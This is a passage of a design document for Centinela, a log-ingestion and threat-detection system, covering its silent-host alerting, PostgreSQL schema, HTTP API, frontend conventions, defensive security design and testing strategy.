A monitor must not take Centinela's own absence for a host's. While Centinela is stopped, its database is down or its machine is suspended, hosts cannot deliver: their shippers keep the logs and try again, Fluent Bit after a wait that grows to 2,000 seconds (its `scheduler.cap`). So the runner raises nothing until its runs have followed each other for 45 minutes (`MONITOR_GRACE_MS`), counted from when it starts, and again from a gap of more than five minutes between two runs (a suspended machine, a clock that jumped ahead) and from a run that fails (the database did not answer, so ingest did not either). A clock set back adds nothing to the wait and takes nothing away. After the wait a host that has still not delivered is silent, and its alert's first sighting is still its last signal. A silent-host alert can therefore come up to 45 minutes after a restart; the hosts page shows the status at once.

`centinela-host-silent` (medium, T1685 Disable or Modify Tools, tactic `defense-impairment`): a host whose last signal (§8.3) is older than its limit is silent, and gets one alert with dedup key `centinela-host-silent|<host>`, first sighting the last signal and last sighting the run that raised it. While the host stays silent no other alert is raised: a run skips a host whose newest alert's last sighting is at or after the host's last signal. Once the host is back and goes quiet again, the new silence starts after that and raises again: a new alert, or one more count on the open one when the host was back for less than the suppression window (§7). A host with no limit is never silent, and one added but never heard from is waiting, not silent.

T1562 (Impair Defenses), which a silent log shipper is usually filed under, is not in the ATT&CK data the repository ships (Enterprise, 2026-07-31); T1685 is its technique there for stopping or reconfiguring a security tool.

## 8. Storage (PostgreSQL 16)

Migration `001` (S0, `packages/server/migrations/001_initial-schema.sql`):

```sql
CREATE TABLE events (
  id           uuid PRIMARY KEY,
  ts           timestamptz NOT NULL,
  ingested_at  timestamptz NOT NULL DEFAULT now(),
  source       text NOT NULL,
  host         text NOT NULL,
  category     text NOT NULL,
  action       text NOT NULL,
  outcome      text NOT NULL,
  user_name    text,
  src_ip       inet,
  src_port     integer,
  message      text NOT NULL,
  fields       jsonb NOT NULL DEFAULT '{}'::jsonb
);
CREATE INDEX events_ts_idx         ON events (ts DESC, id DESC);
CREATE INDEX events_source_ts_idx  ON events (source, ts DESC);
CREATE INDEX events_host_ts_idx    ON events (host, ts DESC);
CREATE INDEX events_src_ip_ts_idx  ON events (src_ip, ts DESC);
CREATE INDEX events_user_ts_idx    ON events (user_name, ts DESC);
CREATE INDEX events_action_ts_idx  ON events (action, ts DESC);
CREATE INDEX events_message_fts    ON events USING gin (to_tsvector('simple', message));

CREATE TABLE alerts (
  id          uuid PRIMARY KEY,
  rule_id     text NOT NULL,
  rule_title  text NOT NULL,
  rule_type   text NOT NULL CHECK (rule_type IN ('sigma', 'correlation')),
  level       text NOT NULL CHECK (level IN ('informational', 'low', 'medium', 'high', 'critical')),
  status      text NOT NULL DEFAULT 'new' CHECK (status IN ('new', 'acknowledged', 'closed')),
  resolution  text CHECK (resolution IN ('true_positive', 'false_positive', 'benign')),
  note        text,
  dedup_key   text NOT NULL,
  group_key   text,
  host        text,
  techniques  text[] NOT NULL DEFAULT '{}',
  tactics     text[] NOT NULL DEFAULT '{}',
  entities    jsonb NOT NULL DEFAULT '{"ips":[],"users":[],"hosts":[]}'::jsonb,
  first_seen  timestamptz NOT NULL,
  last_seen   timestamptz NOT NULL,
  count       integer NOT NULL DEFAULT 1,
  author      text,
  rule_url    text,
  license     text,
  created_at  timestamptz NOT NULL DEFAULT now(),
  updated_at  timestamptz NOT NULL DEFAULT now()
);
CREATE INDEX alerts_last_seen_idx    ON alerts (last_seen DESC, id DESC);
CREATE INDEX alerts_status_level_idx ON alerts (status, level);
CREATE INDEX alerts_rule_idx         ON alerts (rule_id);
CREATE INDEX alerts_dedup_open_idx   ON alerts (dedup_key) WHERE status <> 'closed';
CREATE INDEX alerts_techniques_idx   ON alerts USING gin (techniques);

CREATE TABLE alert_events (
  alert_id  uuid NOT NULL REFERENCES alerts (id) ON DELETE CASCADE,
  event_id  uuid NOT NULL,
  PRIMARY KEY (alert_id, event_id)
);

CREATE TABLE rule_state (
  rule_id     text PRIMARY KEY,
  enabled     boolean NOT NULL,
  updated_at  timestamptz NOT NULL DEFAULT now()
);
```

S6 adds `admin_sessions` (HMAC of the session token, user name, created, last seen, expiry, IP, user agent), `ingest_tokens` (SHA-256 of the secret, label, display prefix, created/last used/revoked timestamps and actors; migration 005 adds its scope, §8.2) and `audit_log` (time, actor, action, target, IP, `details` jsonb; `seq`, an identity column added by migration `003_audit-log-sequence.sql`, orders the rows) in migration `002_auth-sessions-tokens-audit.sql`. Integration tests create a throwaway schema per run and drop it afterwards.

### 8.1 Organizations, streams and the checkpoint (S12, migration 004)

```sql
CREATE TABLE tenants (
  id          uuid PRIMARY KEY,
  slug        text NOT NULL UNIQUE,
  name        text NOT NULL,
  created_at  timestamptz NOT NULL DEFAULT now()
);  -- one row: 00000000-0000-7000-8000-000000000001, 'default'

CREATE TABLE ingest_streams (
  id             uuid PRIMARY KEY,
  tenant_id      uuid NOT NULL DEFAULT '00000000-0000-7000-8000-000000000001' REFERENCES tenants (id),
  kind           text NOT NULL CHECK (kind IN ('token', 'upload', 'cli', 'collector', 'connector')),
  token_id       uuid REFERENCES ingest_tokens (id),  -- null for INGEST_TOKEN and for kinds without a token
  source         text NOT NULL,
  host           text NOT NULL,                       -- the request's host (IngestContext.host)
  first_seen_at  timestamptz NOT NULL DEFAULT now(),
  last_seen_at   timestamptz NOT NULL DEFAULT now(),
  last_event_ts  timestamptz,
  accepted       bigint NOT NULL DEFAULT 0,
  rejected       bigint NOT NULL DEFAULT 0,
  late           bigint NOT NULL DEFAULT 0
);
CREATE UNIQUE INDEX ingest_streams_path_idx
  ON ingest_streams (tenant_id, kind, token_id, source, host) NULLS NOT DISTINCT;

ALTER TABLE events ADD COLUMN stream_id uuid;          -- null for events stored before S12

CREATE TABLE detector_checkpoints (
  tenant_id      uuid NOT NULL DEFAULT '00000000-0000-7000-8000-000000000001' REFERENCES tenants (id),
  name           text NOT NULL DEFAULT 'live',
  position       uuid,                 -- id of the last event handed to the reorder buffer
  state          bytea NOT NULL,       -- gzip of the JSON snapshot (§6.3)
  state_version  integer NOT NULL,
  updated_at     timestamptz NOT NULL DEFAULT now(),
  PRIMARY KEY (tenant_id, name)
);
```

- **Organizations.** Centinela has one organization until S38. The column arrives early because adding it late means migrating every table and reviewing every query: every table created from migration 004 on has `tenant_id`, and its unique keys start with it. `packages/shared` exports the id of the default organization as `DEFAULT_TENANT_ID`. S19 adds the column to the tables that existed before (`events`, `alerts`, `alert_events`, `rule_state`, `ingest_tokens`, `audit_log`, `admin_sessions`) when it rebuilds `events` for partitioning. Until S38 no code path reads or writes another organization: `tenant_id` is a column, not yet a security boundary, and nothing may present it as one.
- **Streams.** A stream is one delivery path: who sent the events, for which source and host. A row is created on first use, and its counters and last signal are updated once per ingest call, after its events are stored; a failure there is logged and does not fail the call (S16-R15). `events.stream_id` answers "which credential delivered this event", which is what an analyst needs after a token is found compromised, and it tells the server's events from the command line's when a checkpoint is restored. `token_id` is null until S11 passes the token of a request to the pipeline.
- `host` is a query parameter, so the holder of a token chooses how many rows it creates: a token may own at most 1,000 streams, and the request that would create one more is `403`. Since S11 the router passes the id of the stored token that authenticated the request, so the bound counts per token; `INGEST_TOKEN` has no row, its streams have a null `token_id` and share one bound.

### 8.2 Token scope (S11, migration 005)

```sql
ALTER TABLE ingest_tokens
  ADD COLUMN allowed_sources text[] NOT NULL DEFAULT '{}',   -- source types; empty: every source
  ADD COLUMN allowed_hosts   text[] NOT NULL DEFAULT '{}';   -- lower-cased host names or prefixes ending in *; empty: every host
```

Tokens created before the migration have empty lists and keep working. `INGEST_TOKEN` is never scoped. How the scope is checked is in §9.

### 8.3 Hosts (S14, migration 006)

```sql
CREATE TABLE hosts (
  tenant_id             uuid NOT NULL DEFAULT '00000000-0000-7000-8000-000000000001' REFERENCES tenants (id),
  name                  text NOT NULL,
  silent_after_seconds  integer DEFAULT 86400     -- null: the host comes and goes and is never silent
                        CHECK (silent_after_seconds IS NULL OR silent_after_seconds BETWEEN 60 AND 31536000),
  note                  text CHECK (note IS NULL OR length(note) <= 1000),
  created_at            timestamptz NOT NULL DEFAULT now(),
  updated_at            timestamptz NOT NULL DEFAULT now(),
  PRIMARY KEY (tenant_id, name)
);
-- and alerts.rule_type also accepts 'system' (§7.1)
```

`hosts` holds what an analyst states about a machine. What Centinela observes comes from `ingest_streams` grouped by host, leaving out the `upload` and `cli` streams (an old file uploaded today is not the machine sending): the source types, the first and last signal, the newest event time, the lines refused, and the events of the last 24 hours, counted by arrival through the event id (ids are UUIDv7 from the server's clock, so the primary key finds them). A host is listed when it is declared, seen, or both (`declared`); a host only seen has the default limit of a day. A row is named by the host a shipper's requests give (`host=`), not by the host each event names: a Fluent Bit host (§2.5) is the machine itself, and a sender of the syslog collector (§2.4) is its `host`, with every event it forwarded counted under that name. A sender that stands for several machines (a network in `match` and a `hosts` list, like `linux-servers` in `collector.example.yml`) is therefore one row, and `centinela-host-silent` calls it silent only when none of its machines sends; a machine that must be watched on its own needs a sender of its own, like `fw-01` there (S14-18). `lagSeconds` is the last signal minus the newest event time. `linesRejected` counts the stream's `rejected` lines, which includes events naming another host than the token allows: a name typed differently from the one in the machine's logs shows up there.

Status (`HostStatus`): `waiting` before the first signal, `silent` when the last signal is older than `silent_after_seconds`, `ok` otherwise or with no limit. The list returns at most 1,000 hosts by name; the monitor reads every host without the counts of the last 24 hours.

Going down from migration 006 deletes the `system` alerts, which cannot outlive their type, and drops `hosts`. The `host.create` and `host.update` rows of `audit_log` stay: the audit log is never rewritten. A version from before S14 refuses to list a page of the audit log that holds an action it does not know, so after that rollback its audit log can be read only filtered by action. From S14 on the reader takes any action name (`storedAuditActionSchema` in `packages/shared`): `GET /api/audit` returns the entry and the dashboard shows the action as it is stored, so a later rollback leaves the log readable. Writing an entry and the `action` filter still take only `AUDIT_ACTIONS` (S14-R10).

### 8.4 Connectors (S17, migrations 007 and 008)

```sql
CREATE TABLE connectors (
  tenant_id        uuid NOT NULL DEFAULT '00000000-0000-7000-8000-000000000001' REFERENCES tenants (id),
  id               uuid NOT NULL,
  kind             text NOT NULL CHECK (kind IN ('m365')),
  name             text NOT NULL CHECK (name ~ '^[a-z0-9][a-z0-9._-]{0,63}$'),
  settings         jsonb NOT NULL,           -- the kind's settings, validated on every read
  credentials      bytea NOT NULL CHECK (octet_length(credentials) BETWEEN 30 AND 8192),  -- sealed (§2.6)
  enabled          boolean NOT NULL DEFAULT true,
  position         jsonb,                    -- the kind's position; null before the first run
  last_run_at      timestamptz,
  last_success_at  timestamptz,
  last_error_code  text,
  last_error       text CHECK (last_error IS NULL OR length(last_error) <= 500),
  last_error_at    timestamptz,
  failures         integer NOT NULL DEFAULT 0 CHECK (failures >= 0),
  next_run_at      timestamptz,              -- null: due now
  created_at       timestamptz NOT NULL DEFAULT now(),
  updated_at       timestamptz NOT NULL DEFAULT now(),
  PRIMARY KEY (tenant_id, id),
  UNIQUE (tenant_id, name)
);
```

`position` is written only in the transaction that stores the events it covers, or alone when a chunk stores none (§2.6). A connector deleted while it runs makes that write find no row, which rolls the chunk back and ends the run. Rows are read back through zod (settings, kind, error code), and the position by the kind before use: a position that does not validate stops the connector with an error rather than starting over. A row whose kind or settings do not validate is skipped by the scheduler, which says so once, and `GET /api/connectors` lists it apart, by what names it, so that it can be removed (S17-R16, §9). An installation keeps at most 20 connectors. The events a connector stored stay when it is deleted, with their stream.

```sql
CREATE TABLE connector_records (              -- migration 008 (S17-R15)
  tenant_id     uuid NOT NULL DEFAULT '00000000-0000-7000-8000-000000000001',
  connector_id  uuid NOT NULL,
  record_id     uuid NOT NULL,               -- the record's `Id`, a GUID in Microsoft 365's schema
  stored_at     timestamptz NOT NULL,
  PRIMARY KEY (tenant_id, connector_id, record_id),
  FOREIGN KEY (tenant_id, connector_id) REFERENCES connectors (tenant_id, id) ON DELETE CASCADE
);
CREATE INDEX connector_records_stored_at_idx ON connector_records (tenant_id, connector_id, stored_at);
```

`connector_records` holds the id of every record a connector stored, so that a record the feed repeats is stored once (§2.6). A row is written in the transaction that stores the record's event and the position, and a successful run removes the rows older than nine days: Microsoft keeps content for seven, and how long after a record it can repeat it is not documented, so a repeat later than that is stored again. The rows go with their connector; one removed and added again starts without them and reads the last day again.

Going down from migration 008 drops `connector_records` and nothing else: a version from before it stores a record again when the feed repeats it. Going down from 007 drops `connectors`, with every sealed secret and every position, and leaves events, streams and the `connector.*` rows of `audit_log`, which an older version lists as stored actions (S14-R10). It does not leave events that version can read: the reader of stored events checks `source` against the sources it knows (`eventFromRow`), so in a version from before S17 a page of events that holds a Microsoft 365 event answers `400` whole, as does that event on its own (S17-R17; shown in this version with an event of a source it does not know), and the detector's reading of stored events when the server starts goes through the same reader. The same holds for every session that added a source, back to the version before it. The events are intact and are read again by a version that knows their source.

## 9. HTTP API

JSON over HTTP, all under `/api`. Request and response schemas live in `packages/shared/src/api.ts`. Errors use `application/problem+json`: `{ "type", "title", "status", "detail", "errors"? }`. List endpoints use keyset pagination: `limit` (default 50, max 200) and an opaque `cursor` (base64url of `ts|id`); responses are `{ "items": [...], "nextCursor": string | null }`. Times are ISO 8601; `from`/`to` default to the last 24 hours. The `status` and `level` filters accept comma-separated lists (`level=high,critical`); boolean filters are `true`/`false`.

| Method and path | Purpose | Main parameters | Response |
| --- | --- | --- | --- |
| `GET /api/health` | liveness and database check | — | `{ status, db, version }` |
| `POST /api/ingest` | ingest lines from agents and scripts | query `source`, `host`, `tz`, `ack` (`evaluated`, the default, or `stored`; §6.2); body `text/plain` lines or `application/x-ndjson`, optionally `Content-Encoding: gzip`; `Authorization: Bearer <token>`. `403` outside the token's scope, or when the token already delivers for 1,000 source and host pairs (§8.1); `429` and `503` with `Retry-After` (below) | `IngestSummary` |
| `POST /api/ingest/upload` | file upload from the dashboard | query `source`, `host`, `tz`; body `text/plain` (≤ 5 MB). No token: requires the dashboard session and the CSRF header (S6), in every environment. Always answers with final counts | `IngestSummary` |
| `GET /api/events` | search events | `from`, `to`, `source`, `host`, `user`, `ip`, `action`, `outcome`, `q` (full text), `cursor`, `limit` | page of `NormalizedEvent` |
| `GET /api/events/:id` | one event | — | `NormalizedEvent` |
| `GET /api/alerts` | list alerts | `status`, `level`, `ruleId`, `technique`, `host`, `ip`, `user`, `from`, `to`, `cursor`, `limit` | page of `Alert` |
| `GET /api/alerts/:id` | alert detail | — | `{ alert, rule: RuleMeta, monitor: MonitorMeta, events: NormalizedEvent[] }` (first 100 events; `rule` or `monitor` null, §7.1) |
| `PATCH /api/alerts/:id` | triage | body `{ status, resolution?, note? }` | `Alert` |
| `POST /api/alerts/bulk` | bulk triage | body `{ ids: string[], status, resolution? }` | `{ updated: number }` |
| `GET /api/rules` | list rules | `q`, `level`, `technique`, `origin`, `supported`, `enabled`, `cursor`, `limit` | page of `RuleMeta & { matches: number }` |
| `GET /api/rules/:id` | rule detail | — | `{ rule: RuleMeta, source: string }` (YAML text) |
| `PATCH /api/rules/:id` | enable or disable | body `{ enabled }` | `RuleMeta` |
| `GET /api/stats/overview` | dashboard numbers | `from`, `to`, `bucket` (`5m`, `1h`, `1d`) | `{ events, alerts: { total, byLevel, byStatus }, eventsOverTime, alertsOverTime, topSourceIps, topUsers, topRules }` |
| `GET /api/attack` | ATT&CK matrix data | `from`, `to` | `{ tactics: [{ id, shortname, name, techniques: [{ id, name, url, rules, alerts }] }] }` |
| `GET /api/stream` | live changes (SSE) | — | events `alert.created`, `alert.updated`, `ping` |
| `GET /api/rules/:id/playbook` | content pack (S7) | `lang` (`en` default, `es`) | `PlaybookResponse`: `{ ruleId, lang, playbook: { summary, whatItDetects, whyItMatters, triageSteps, falsePositives, responseSteps, severityRationale }, rule: { title, author, url, license }, generated: { tool, model, at, review, notice } }`; `404` when the rule is unknown or has no playbook |
| `POST /api/auth/login`, `POST /api/auth/logout`, `GET /api/auth/me` | session auth (S6) | login body `{ username, password }` | `SessionInfo` (`204` for logout) |
| `GET /api/tokens` | ingest tokens (S6) | — | `{ items: IngestToken[] }` (newest 200, revoked included, never secrets) |
| `POST /api/tokens` | create an ingest token (S6) | body `{ label, sources?, hosts? }` (scope, S11) | `201 { token: IngestToken, secret }` (secret shown once) |
| `POST /api/tokens/:id/revoke` | revoke an ingest token (S6) | — | `IngestToken` |
| `GET /api/audit` | audit log (S6) | `action`, `cursor`, `limit` | page of `AuditEntry` |
| `GET /api/hosts` | hosts (S14, §8.3) | — | `{ items: HostSummary[] }` (at most 1,000, by name) |
| `PATCH /api/hosts/:name` | state a host's limit or note (S14) | body `{ silentAfterSeconds?: 60 to 31,536,000 or null, note?: ≤ 1,000 characters or null }`; `404` for a host Centinela does not know | `HostSummary` |
| `POST /api/hosts` | add a host with Fluent Bit (S14, §2.5) | body `{ name, system: 'linux' or 'windows', sources (those of the system; on Linux the auth log or the journal, not both, S14b), channels? (Windows: `security`, `sysmon`), serverUrl }` | `201 { host: HostSummary, token: IngestToken, secret, config: { filename, text } }` (secret shown once, inside the configuration too) |
| `GET /api/connectors` | connectors (S17, §2.6) | — | `{ items: ConnectorSummary[], unreadable: UnreadableConnector[], available }` (at most 20, by name; `unreadable`: stored connectors this version cannot read, as `{ id, name, kind, updatedAt }`; `available` false without `CONNECTOR_SECRET_KEY`; never credentials) |
| `POST /api/connectors` | add a connector (S17) | body `{ kind: 'm365', name, settings: { tenantId, clientId, contentTypes, domains, pollSeconds? }, credentials: { clientSecret } }`; `409` for a name taken or a twenty-first connector; `503` without `CONNECTOR_SECRET_KEY` | `201 ConnectorSummary` |
| `PATCH /api/connectors/:id` | turn it on or off, change its settings, replace its secret (S17) | body `{ enabled?, settings?, credentials? }`; the name cannot change; `503` for credentials without `CONNECTOR_SECRET_KEY` | `ConnectorSummary` |
| `DELETE /api/connectors/:id` | remove a connector (S17); its events stay | — | `204` |
| `POST /api/connectors/:id/test` | ask the source for a token and its subscriptions with the stored credentials (S17); changes nothing; `409` while a test of it runs | — | `ConnectorTestResult`: `{ ok, error, subscriptions, checkedAt }` |

Connectors (S17, §2.6): every route is behind the dashboard session, and changes behind CSRF too. `POST` validates the body, seals the credentials with the new connector's id, and in one transaction checks the bound of 20 and the name, inserts the row and records `connector.create` with the kind, name and settings; a name taken by a request at the same moment is `409` too. `PATCH` records `connector.update` with what changed, and `credentials: 'replaced'` for a new secret, never the secret; a different `tenantId` is `409` (S17-12), the name cannot be sent (`400`), and any change makes the connector due at once. `DELETE` records `connector.delete`; the events stay. A stored connector whose kind or settings this version cannot read is not among `items`: `GET` names it in `unreadable` with its id, name, kind as stored and last change, and nothing else of what is stored for it; `PATCH` and the test answer `409` for it, and `DELETE` removes it, by what names it and not through its settings (S17-R16). The test asks for a token and the subscriptions with the stored credentials and records nothing: its answer has `ok`, the error (`code`, a message in Centinela's words, the time) and the subscriptions enabled; a second test of the same connector while one runs is `409`. Without `CONNECTOR_SECRET_KEY`, `GET` answers with `available: false`, while `POST`, the test and a `PATCH` with credentials answer `503` with the reason; `PATCH` without credentials and `DELETE` still work. Validation errors name the field and never repeat the secret. The audit actions are `connector.create`, `connector.update` and `connector.delete`.

`POST /api/hosts` checks the server address before it stores anything (`400` with the error on `serverUrl`), then in one transaction declares the host, creates a token labelled `host <name>` scoped to the sources chosen and to the host's name alone, lower-cased (`web-01`, never `web-01.*`: a wider scope let one host's token write for another host whose name extends it, S14-R08), and records `host.create` and `token.create` in the audit log. Adding a host that exists gives it another token; the old one stays until it is revoked. `PATCH` records `host.update`; the alert detail answers `{ alert, rule, monitor, events }`, with `monitor` (`MonitorMeta`, §7.1) for a `system` alert and `rule` null.

Since S6 every endpoint except `GET /api/health`, `POST /api/ingest` (bearer token) and `POST /api/auth/login` requires the dashboard session (`401` without it); state-changing requests also need the `X-CSRF-Token` header (`403` without it). See `docs/SECURITY.md`.

**`POST /api/ingest` in detail (S11).** One request carries one source and one host. The checks run in this order, and every one before the body answers without reading it:

1. Requests without a valid token are counted per client address. An address that sent `RATE_LIMIT_AUTH_PER_MINUTE` of them in its current minute is answered `429` with `Retry-After` until the minute ends, whatever token it then sends: otherwise a guesser past the limit could still find a token. A request counts from before its token is checked and takes its count back when the token is valid, so guesses sent at once cannot all be checked before any of them is counted; the cost is that more than that many requests from one address being checked at the same moment are refused too.
2. The bearer token: `INGEST_TOKEN` (constant-time comparison) or an active stored token (`401` otherwise).
3. The token's own budget, `RATE_LIMIT_INGEST_PER_MINUTE` per token (`INGEST_TOKEN` has one too): `429` with `Retry-After`. Many hosts behind one address no longer share a budget.
4. The query (`400`), the content type and its encoding (`415`): only `identity` and `gzip`.
5. The token's scope (§8.2): a `source` outside `allowed_sources` or a `host` outside `allowed_hosts` is `403`. A host entry is an exact name or a prefix ending in `*`, of letters, digits, `.`, `_`, `-` and `:` (the IPv6 address a device may name itself by in a collector's messages, S16-R16), compared without regard to ASCII case and as plain text: nothing a user types is ever compiled as a regex. A request without `host` is for `unknown`, which a token scoped to hosts does not allow.
6. At most `INGEST_MAX_PENDING` requests past these checks are in progress at once (reading their body, waiting for the pipeline, which runs one batch at a time, or being processed); the next is `503` with `Retry-After: 5`. One token holds at most `INGEST_MAX_PENDING_PER_TOKEN` of those places; while there is room, its next request is `429` with `Retry-After: 5`, so a token that writes its bodies slowly cannot keep every place (S11-09). A request keeps its place until the server is done with it, also when its client leaves first: until its pipeline call settles, or until it fails or its body stops arriving before that. Fluent Bit retries both `429` and `503` and, from version 5.2, waits for the time in `Retry-After`.
7. The body: at most 5 MB once decoded. A gzip body is inflated as it is read and the limit applies to what it inflates to, so a small body that inflates past it is refused with `413` after at most 5 MB of output; the rest of the request is read off the connection and discarded without being inflated.
8. The pipeline, with the token's id as the stream's `tokenId` (§8.1). A parsed event that names its own host (a syslog header, Sysmon's `Computer`) outside the token's hosts is rejected with `host not allowed for this token` and counted in the answer and in the stream's `rejected`: the scope covers what the events say, not only what the request says.

A rejected line is never stored, is counted in `rejected`, and the first 20 are listed with their line number and one of the server's fixed reasons, never text from the line. Besides a parser's own reason (`not a syslog line`, `invalid JSON`, ...): `host not allowed for this sender` (a message through the collector names a host outside its sender's `hosts`, §4.5), `host not allowed for this token`, `invalid timestamp`, `timestamp too far in the future` (§6.2), and `refused by the database: <class> (SQLSTATE <code>)` for an event PostgreSQL refuses for what it is (§2.3). A request with rejected lines still answers `200` and stores the others, so a shipper does not send it again. A `5xx` because a batch could not be stored means nothing of that batch was stored, and the shipper sends the request again. A batch is 1,000 lines: the collector never puts more in one request, so for it such a request stored nothing. A request of more lines whose later batch fails has its earlier batches stored, and sending it again stores those a second time, as before S16 (events are not deduplicated). Nothing after the store fails a request: when the stream's counters cannot be written at the end of a call, the request still answers `200` with its summary, the stream lacks that request's numbers, and the server logs the error (S16-R15).

NDJSON lines are read by what the source's parser takes (`Parser.input`, §4):

| JSON value | `line` source | `object` source |
| --- | --- | --- |
| a string | the string | the string (the parser reads JSON from it) |
| an object | its string `message`; without one the line is rejected (`no message in object`) | the object's JSON text, whatever keys it has |
| anything else, or not JSON | rejected (`invalid NDJSON line`) | rejected (`invalid NDJSON line`) |

So an event a shipper wraps with a `message` key (Winlogbeat does) still reaches an `object` parser whole (this closed S5-09). Reading the shapes shippers give to Windows events is the Windows parser's job (§4.4).

A token is created with `POST /api/tokens` `{ label, sources?, hosts? }`: each source type at most once and at most 100 host entries, hosts lower-cased and repeats dropped. The audit entry `token.create` records the scope. The dashboard's form offers both.

## 10. Realtime

`GET /api/stream` sends `text/event-stream` with `event: alert.created` / `event: alert.updated` and the `Alert` as JSON in `data`, plus a `ping` comment every 25 seconds. The hub keeps a bounded set of clients (default 50) and drops slow clients. The web client reconnects with backoff and refetches the alerts list after reconnecting.

## 11. Frontend (`packages/web`)

- Structure: `src/app` (router, providers, layout), `src/pages`, `src/features/<area>` (alerts, events, attack, rules, ingest, hosts, connectors, overview), `src/components/ui`, `src/api` (typed client and TanStack Query hooks), `src/i18n` (`en.json`, `es.json`), `src/mocks` (MSW handlers and fixtures).
- URL search params are the source of truth for filters, so every view is shareable.
- Visual direction (S7b, `docs/decisions/S7b.md`): a true black base (dark theme by default, light alternative) with neutral greys for structure and off-white text; colour only in small areas that carry meaning: yellow for primary actions, selection and focus, red for danger only, a calm blue for links and information; severities run red, orange, amber, muted blue and grey, and charts and heat maps use one calm sequential scale. Base text 14 px with tabular numbers in Atkinson Hyperlegible Next; Atkinson Hyperlegible Mono only for raw logs, ids and code. Both fonts are self-hosted, so the dashboard makes no request to another origin.
- Severity must be readable without color: badges carry the text label and a five-pip level meter.
- Accessibility: visible focus, keyboard navigation in tables (arrow keys, Enter opens), drawers trap focus and close with Escape, charts have text alternatives.
- i18n: `en` and `es` (neutral Latin American Spanish), formatted dates and numbers per locale, technique names stay in English (official ATT&CK names).

## 12. Security design

- Trust boundaries: log sources → ingest endpoint (authenticated by token); network senders → syslog collector (S16: each listener's allowed networks; TLS, with client certificates to authenticate senders; plain TCP and UDP only where configured); browser → API (session cookie plus CSRF header, S6); server → Microsoft 365 (S17: outbound HTTPS only, to `login.microsoftonline.com` and `manage.office.com`, with the organization's own application credentials); repository → rules (trusted).
- Connectors (S17, §2.6): what a source answers is untrusted like a log line. Every answer is checked with zod, cut at a size limit and given a deadline, and a blob is also limited in the values it may hold before it is parsed; a redirect is never followed; a URL it hands back gets the bearer token only inside the tenant's feed on `manage.office.com`; error messages are Centinela's words with codes checked by pattern, never the source's text. Credentials are sealed with AES-256-GCM under a key derived from `CONNECTOR_SECRET_KEY`, bound to their row, and never leave the server: no API answer, log line, error or audit row carries them. Polling runs on the wall clock outside the detection engine, and the network work never holds the pipeline's queue.
- Attacker-controlled data: every log line and every field derived from it. Rendered as text only, stored with parameterized queries, matched with linear-time regexes, never executed.
- Limits: 5 MB per ingest request once decoded (gzip included), 8,192 characters per message and per field, 512 per user name (an index entry holds at most 2,704 bytes), 1,000 lines per batch, rate limits per token on ingest and per client address on `/api/auth/*` and on ingest requests without a valid token, at most `INGEST_MAX_PENDING` ingest requests in progress (`503` past it), sign-in lockout, bounded SSE clients, 100,000 events waiting in the reorder buffer, 1,000 streams per token, 10,000 alerts held after a failed write.
- A token may be scoped to source types and hosts (S11): checked on the request and on the host each parsed event names, so a compromised shipper writes only for its own hosts (§9).
- Syslog (S16): anyone can forge the source address of a UDP datagram and read or change plain TCP on the path, so every message keeps how it arrived (`syslog.transport`; only `mtls` authenticates the sender) and the sender's address (`syslog.peer`). A sender names only the hosts its configuration lists, checked by the server where the host is read, and on a listener with a client CA a certificate must be its sender's own (S16-R08, §2.4, §4.5). The collector's limits: message size, messages per second per address, connections per listener and per address, a deadline for each frame and for the TLS handshake, idle time, and the size of its spool (§2.4).
- XML (S15) is read only from Sysmon for Linux, by a reader of its one schema: no DOCTYPE, no entity but the five predefined ones, no comments, CDATA or processing instructions, three levels, 320 elements, 8 attributes of at most 1,024 characters, and at most 65,536 characters, in time linear in the input (§4.7). Nothing it reads is expanded, fetched, evaluated or used as a pattern. An event that rsyslog cut at its message size (8 KB by default), or that is longer than a line, is read up to the cut and marked `log.flags: truncated` (S15-R01): a command line padded past that size no longer hides its process, though what follows the cut is not seen; the journal keeps longer messages (§4.8).
- Sysmon for Linux's events (S15) are trusted as process, network and file events, but any local user can log under the name `sysmon` (`logger -t sysmon`). In `/var/log/syslog` nothing tells those lines from Sysmon's, so `sysmon_linux` trusts whoever can log on the host. The journal can: an entry is read as Sysmon's only when journald's own fields say the `sysmon` process wrote it as root (§4.8); otherwise it is an ordinary message, whose program is what the sender claimed, as in a syslog file.
- A line the database refuses cannot stop a shipper (S16-R09): an event PostgreSQL refuses for what it is becomes a rejected line and the rest of its batch is stored, at a cost that grows with the number of refused events (§2.3). Parsers still cut what is known to be refused (a user name too long for its index, half a surrogate pair), so this is the second line of defense, not the first.
- Event time is attacker-controlled like the rest of a log line. Detection runs on `min(ts, receivedAt)` and events dated more than a day ahead are rejected, so a timestamp from the future cannot move the detector's clock (§6.2). The saved detector state is validated like any other input before it is restored (§6.3).
- Authentication (S6): one admin (argon2id hash in `ADMIN_PASSWORD_HASH`), server-side sessions in PostgreSQL behind an httpOnly `__Host-centinela` cookie, CSRF double-submit (`__Host-centinela-csrf` cookie repeated in `X-CSRF-Token`) on every state-changing request, ingest tokens stored hashed, audit log of analyst actions. Over plain HTTP on localhost outside production the two cookies are `centinela-local` and `centinela-local-csrf`, without `Secure`, because WebKit refuses `Secure` cookies there (S8; `docs/SECURITY.md`).
- Headers: API responses carry `helmet` headers with `default-src 'none'` and `Cache-Control: no-store`; the HTML (nginx in Docker, Vite in development) carries a strict Content Security Policy defined in `packages/web/security/headers.ts`.
- Secrets only in environment variables; production refuses to start with development defaults or without the admin credentials.
- `docs/THREAT_MODEL.md` has the full analysis; `docs/SECURITY.md` the operator's guide.

## 13. Testing strategy

| Layer | Tooling | Examples |
| --- | --- | --- |
| Unit | Vitest | parser cases, modifiers, condition grammar, correlation windows, alert dedup |
| Golden | Vitest | SigmaHQ regression samples must match their rules; content-pack fixtures (S7) |
| API | Vitest + Supertest + real PostgreSQL | each endpoint, validation errors, pagination |
| End to end | Vitest | loggen `--small` → pipeline → alerts compared with `ground-truth.json`; Fluent Bit's records sent as a host's generated configuration says raise the same alerts as the same events in other shapes (S14) |
| Captures | Vitest + real PostgreSQL | each sanitized capture in `scripts/captures/captures.json` through the ingest endpoint, with the accepted lines and alerts it must give; no address, SID, e-mail address or SSH key fingerprint outside the placeholders (S14) |
| UI | Vitest + React Testing Library + MSW | filters, triage actions, i18n parity, hostile strings |
| Collector | Vitest, real sockets, certificates made with `openssl` in the test | framing, TLS, allowed networks, the hosts and certificate names of senders, limits, the spool across an outage and a restart; end to end with the server (S16) |
| Hostile input | Vitest | XML with entities, a DOCTYPE, deep nesting and a megabyte of attributes rejected within a time bound, and an event that ends early read up to the cut within it (S15, `test/parsers/sysmon-linux-xml.test.ts`, `sysmon-linux-cut.test.ts`) |
